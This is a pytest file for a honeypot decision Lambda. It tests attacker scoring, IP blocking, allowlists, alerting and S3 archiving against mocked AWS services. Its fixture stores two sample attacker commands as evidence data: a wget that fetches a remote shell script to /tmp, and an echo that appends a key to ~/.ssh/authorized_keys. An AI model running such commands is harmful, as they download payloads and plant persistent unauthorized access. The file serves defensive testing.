"""Tests for hp-decide, against moto (DynamoDB, S3, SSM) and a fake hp-alerter."""

from __future__ import annotations

import json
import sys
from datetime import UTC, datetime, timedelta
from decimal import Decimal
from pathlib import Path

import boto3
import pytest
from botocore.exceptions import ClientError
from moto import mock_aws

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

import handler

NOW = datetime(2026, 12, 5, 12, 0, tzinfo=UTC)
IP = "203.0.113.45"
SESSION = "euw1-3f9a1c2b7d4e"
BUCKET = "hp-raw-logs-test"


class FakeLambda:
    def __init__(self, missing=False):
        self.missing, self.calls = missing, []

    def invoke(self, **kwargs):
        if self.missing:
            raise ClientError(
                {"Error": {"Code": "ResourceNotFoundException"}}, "Invoke"
            )
        self.calls.append(kwargs)
        return {"StatusCode": 202}


@pytest.fixture
def aws(monkeypatch):
    monkeypatch.setenv("AWS_DEFAULT_REGION", "us-east-1")
    monkeypatch.setattr(handler, "ENRICHED_BUCKET", BUCKET)
    with mock_aws():
        handler._dynamodb = None
        db = boto3.resource("dynamodb")
        db.create_table(
            TableName="hp-sessions",
            BillingMode="PAY_PER_REQUEST",
            KeySchema=[{"AttributeName": "session_id", "KeyType": "HASH"}],
            AttributeDefinitions=[
                {"AttributeName": "session_id", "AttributeType": "S"}
            ],
        )
        db.create_table(
            TableName="hp-attackers",
            BillingMode="PAY_PER_REQUEST",
            KeySchema=[{"AttributeName": "ip", "KeyType": "HASH"}],
            AttributeDefinitions=[{"AttributeName": "ip", "AttributeType": "S"}],
        )
        boto3.client("s3").create_bucket(Bucket=BUCKET)
        db.Table("hp-sessions").put_item(
            Item={
                "session_id": SESSION,
                "sensor": "euw1",
                "src_ip": IP,
                "day": "2026-12-05",
                "start_ts": "2026-12-05T11:50:00.000000Z",
                "geo": {"country": "NL", "lat": Decimal("52.37")},
                "verified": True,
                "analysis": {
                    "session_score": 55,
                    "techniques": [
                        {
                            "id": "T1105",
                            "evidence": "wget http://198.51.100.7/x.sh -O /tmp/x.sh",
                        },
                        {
                            "id": "T1098.004",
                            "evidence": "echo k >> ~/.ssh/authorized_keys" + "x" * 500,
                        },
                    ],
                },
                "schema_version": 1,
            }
        )
        db.Table("hp-attackers").put_item(
            Item={"ip": IP, "kind": "attacker", "attacker_score": 85, "version": 2}
        )
        fake = FakeLambda()
        monkeypatch.setattr(handler, "_lambda", lambda: fake)
        yield db, fake
        handler._dynamodb = None


def _event(**overrides):
    event = {
        "session_id": SESSION,
        "src_ip": IP,
        "sensor": "euw1",
        "verified": True,
        "attacker_score": 85,
        "attacker_breakdown": {
            "worst_session": 55,
            "reputation": 30,
            "multi_sensor": 0,
        },
        "technique_ids": ["T1105", "T1098.004"],
        "abuse_confidence": 100,
        "reputation_status": "ok",
    }
    event.update(overrides)
    return event


def _attacker(db):
    return db.Table("hp-attackers").get_item(Key={"ip": IP})["Item"]


def test_high_score_blocks_alerts_and_saves(aws):
    db, fake = aws
    out = handler.handler(_event(), None, now=NOW)
    assert out == {
        "enriched_key": f"enriched/2026-12-05/{SESSION}.json",
        "blocked": True,
        "alerted": True,
    }

    attacker = _attacker(db)
    assert attacker["block_status"] == "active"
    assert (
        attacker["block_reason"]
        == "attacker_score 85 >= 70: T1105, T1098.004; AbuseIPDB 100"
    )
    assert attacker["block_added_at"] == "2026-12-05T12:00:00.000000Z"
    assert attacker["block_expires_at"] == "2026-12-12T12:00:00.000000Z"
    assert attacker["version"] == 2  # the scorer's lock is left alone

    payload = json.loads(fake.calls[0]["Payload"])
    assert (
        fake.calls[0]["InvocationType"] == "Event"
        and fake.calls[0]["FunctionName"] == "hp-alerter"
    )
    assert (
        payload["type"] == "high_risk_attacker"
        and payload["ip"] == IP
        and payload["country"] == "NL"
    )
    assert (
        payload["techniques"] == ["T1105", "T1098.004"]
        and payload["schema_version"] == 1
    )
    assert len(payload["sample_commands"]) == 2 and all(
        len(s) <= 200 for s in payload["sample_commands"]
    )

    body = (
        boto3.client("s3")
        .get_object(Bucket=BUCKET, Key=out["enriched_key"])["Body"]
        .read()
    )
    record = json.loads(body)
    assert record["session_id"] == SESSION and record["attacker_score"] == 85
    assert (
        record["analysis"]["session_score"] == 55 and record["geo"]["lat"] == 52.37
    )  # Decimal → number


def test_low_score_only_saves(aws):
    db, fake = aws
    out = handler.handler(_event(attacker_score=69), None, now=NOW)
    assert out["blocked"] is False and out["alerted"] is False and fake.calls == []
    assert "block_status" not in _attacker(db)
    assert boto3.client("s3").list_objects_v2(Bucket=BUCKET)["KeyCount"] == 1


def test_unverified_sessions_alert_but_never_block(aws):
    db, _ = aws
    out = handler.handler(_event(verified=False), None, now=NOW)
    assert out["blocked"] is False and out["alerted"] is True
    assert "block_status" not in _attacker(db)


@pytest.mark.parametrize(
    "allowlist",
    [
        "203.0.113.45",
        "198.51.100.1, 203.0.113.0/24",
        "\n203.0.113.45\n",
        "junk, 203.0.113.45",
    ],
)
def test_team_ips_are_never_blocked_or_alerted(aws, allowlist):
    db, fake = aws
    boto3.client("ssm").put_parameter(
        Name="/hp/allowlist/team-ips", Value=allowlist, Type="SecureString"
    )
    out = handler.handler(_event(), None, now=NOW)
    assert (
        out["blocked"] is False
        and out["alerted"] is False
        and out["allowlisted"] is True
    )
    assert fake.calls == [] and "block_status" not in _attacker(db)


def test_other_ips_on_the_allowlist_change_nothing(aws):
    boto3.client("ssm").put_parameter(
        Name="/hp/allowlist/team-ips", Value="198.51.100.1", Type="SecureString"
    )
    assert handler.handler(_event(), None, now=NOW)["blocked"] is True


def test_a_repeat_offender_keeps_its_start_and_gets_a_later_expiry(aws):
    db, _ = aws
    handler.handler(_event(), None, now=NOW)
    handler.handler(_event(attacker_score=90), None, now=NOW + timedelta(days=3))
    attacker = _attacker(db)
    assert attacker["block_added_at"] == "2026-12-05T12:00:00.000000Z"
    assert attacker["block_expires_at"] == "2026-12-15T12:00:00.000000Z"
    assert attacker["block_reason"].startswith("attacker_score 90")


def test_an_expired_block_starts_over(aws):
    db, _ = aws
    handler.handler(_event(), None, now=NOW)
    handler.handler(_event(), None, now=NOW + timedelta(days=10))
    assert _attacker(db)["block_added_at"] == "2026-12-15T12:00:00.000000Z"


def test_a_retry_changes_nothing(aws):
    db, _ = aws
    first = handler.handler(_event(), None, now=NOW)
    before = _attacker(db)
    second = handler.handler(_event(), None, now=NOW)
    assert first == second and _attacker(db) == before


def test_missing_alerter_is_not_an_error(aws, monkeypatch):
    monkeypatch.setattr(handler, "_lambda", lambda: FakeLambda(missing=True))
    out = handler.handler(_event(), None, now=NOW)
    assert out["alerted"] is False and out["blocked"] is True


@pytest.mark.parametrize(
    "event, reason",
    [
        (
            {"reputation_status": "unknown", "abuse_confidence": None},
            "attacker_score 85 >= 70: T1105, T1098.004; AbuseIPDB unknown",
        ),
        ({"technique_ids": []}, "attacker_score 85 >= 70; AbuseIPDB 100"),
        (
            {"technique_ids": ["T1105", 5, None]},
            "attacker_score 85 >= 70: T1105; AbuseIPDB 100",
        ),
    ],
)
def test_block_reason(event, reason):
    assert handler.block_reason(85, _event(**event)) == reason


def test_missing_session_raises_so_step_functions_retries(aws):
    with pytest.raises(handler.SessionNotFound):
        handler.handler(_event(session_id="euw1-000000000000"), None, now=NOW)


@pytest.mark.parametrize("overrides", [{"session_id": "bad"}, {"src_ip": "nope"}])
def test_invalid_input_is_refused(aws, overrides):
    with pytest.raises(ValueError):
        handler.handler(_event(**overrides), None, now=NOW)
